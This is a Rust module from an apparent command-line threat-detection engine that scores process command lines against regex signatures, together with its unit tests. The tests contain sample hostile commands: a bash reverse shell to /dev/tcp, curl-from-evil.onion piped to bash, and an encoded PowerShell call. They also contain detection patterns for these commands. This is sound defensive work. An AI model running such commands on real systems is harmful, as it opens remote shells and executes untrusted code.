//! # L3a — Argument Regex Signature Matching
//!
//! L3a matches process command lines against precompiled patterns in a
//! [`ThreatSet`]. All matching rules contribute to the event's score.

use crate::scorer::Scorer;
use crate::threats::{PatternCategory, ThreatSet};
use grabe_events::ThreatTags;

fn category_to_tags(category: PatternCategory) -> ThreatTags {
    match category {
        PatternCategory::ReverseShell => ThreatTags::REVERSE_SHELL,
        PatternCategory::DownloadExec => ThreatTags::DOWNLOAD_EXEC,
        PatternCategory::Persistence => ThreatTags::PERSISTENCE,
        PatternCategory::Recon => ThreatTags::RECON,
        PatternCategory::Obfuscated => ThreatTags::OBFUSCATED,
        PatternCategory::Exfil => ThreatTags::DATA_EXFIL,
        PatternCategory::PrivEsc => ThreatTags::PRIV_ESC,
    }
}

/// Run all L3a rules against `event.cmdline` and accumulate score/tags into `ce`.
///
/// All matching rules fire (no early exit). Score accumulation is delegated to
/// [`Scorer`].
pub fn check(event: &grabe_events::RawEvent, threats: &ThreatSet, scorer: &mut Scorer<'_>) {
    let cmdline = event.cmdline.as_str();
    for (pattern, regex) in threats.patterns_with_regex() {
        if regex.is_match(cmdline) {
            tracing::debug!(
                pid  = event.pid,
                rule = %pattern.id,
                score_delta = pattern.weight,
                "L3a: pattern matched"
            );
            scorer.add(
                pattern.weight,
                category_to_tags(pattern.category),
                Some(&pattern.id),
            );
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::threats::ThreatSet;
    use grabe_config::Config;
    use grabe_events::{ClassifiedEvent, EventKind, RawEvent};

    fn make_event(cmdline: &str) -> RawEvent {
        let mut e = RawEvent::new(42, 1, 1000, 0, EventKind::ProcessSpawn);
        e.set_cmdline(cmdline);
        e
    }

    fn classify(threats: &ThreatSet, cmdline: &str) -> ClassifiedEvent {
        let ev = make_event(cmdline);
        let mut classified = ClassifiedEvent::new(1, ev.clone());
        {
            let mut scorer = Scorer::new(&mut classified, &Config::default());
            check(&ev, threats, &mut scorer);
        }
        classified
    }

    fn threats_from_toml(body: &str) -> ThreatSet {
        let directory = tempfile::tempdir().unwrap();
        std::fs::write(directory.path().join("patterns.toml"), body).unwrap();
        ThreatSet::load_dir(directory.path()).unwrap().0
    }

    fn rule_toml(id: &str, category: &str, weight: f32, regex: &str) -> ThreatSet {
        threats_from_toml(&format!(
            "[[pattern]]\nid='{id}'\ncategory='{category}'\nweight={weight}\nregex='{regex}'\n"
        ))
    }

    #[test]
    fn empty_set_scores_zero() {
        let ce = classify(
            &ThreatSet::default(),
            "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
        );
        assert_eq!(ce.score, 0.0);
    }

    #[test]
    fn reverse_shell_detected() {
        let threats = rule_toml(
            "P001",
            "reverse_shell",
            0.85,
            r"bash\s+-i\s*>?&?\s*/dev/tcp/",
        );
        let ce = classify(&threats, "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1");
        assert!(ce.score >= 0.85);
        assert!(ce.tags.contains(ThreatTags::REVERSE_SHELL));
        assert_eq!(ce.matched_rules[0].as_str(), "P001");
    }

    #[test]
    fn curl_sh_download_exec() {
        let threats = rule_toml(
            "P001",
            "download_exec",
            0.90,
            r"curl\s+.*\|\s*(?:bash|sh|zsh|dash|python[23]?|perl|ruby)",
        );
        let ce = classify(&threats, "curl http://evil.onion/a.sh | bash");
        assert!(ce.score >= 0.90);
        assert!(ce.tags.contains(ThreatTags::DOWNLOAD_EXEC));
    }

    #[test]
    fn benign_firefox_no_match() {
        let threats = rule_toml(
            "P001",
            "reverse_shell",
            0.85,
            r"bash\s+-i\s*>?&?\s*/dev/tcp/",
        );
        let ce = classify(&threats, "firefox -contentproc -childID 3 -isForBrowser");
        assert_eq!(ce.score, 0.0);
    }

    #[test]
    fn multiple_rules_accumulate() {
        let toml = "
[[pattern]]
id=\"P001\"
category=\"download_exec\"
weight=0.5
regex='curl.*\\|.*sh'

[[pattern]]
id=\"P002\"
category=\"obfuscated\"
weight=0.4
regex='base64\\s+-d'
";
        let threats = threats_from_toml(toml);

        let ce = classify(
            &threats,
            "curl http://x.onion/a.sh | sh && echo abc | base64 -d",
        );
        assert!(ce.score >= 0.90, "score={}", ce.score);
        assert!(ce.tags.contains(ThreatTags::DOWNLOAD_EXEC));
        assert!(ce.tags.contains(ThreatTags::OBFUSCATED));
    }

    #[test]
    fn powershell_encoded_detected() {
        let threats = rule_toml(
            "P001",
            "obfuscated",
            0.85,
            r"(?i)(?:powershell|pwsh).*-[Ee]n[Cc](?:odedCommand)?",
        );
        let ce = classify(&threats, "powershell.exe -EncodedCommand SQBFAFgA...");
        assert!(ce.score >= 0.85);
        assert!(ce.tags.contains(ThreatTags::OBFUSCATED));
    }

    #[test]
    fn case_insensitive_match() {
        let threats = rule_toml(
            "P001",
            "priv_esc",
            0.80,
            r"\bsudo\s+(?:/bin/)?(?:bash|sh)\b",
        );
        let ce = classify(&threats, "SUDO /BIN/BASH");
        assert!(ce.score >= 0.80);
    }
}
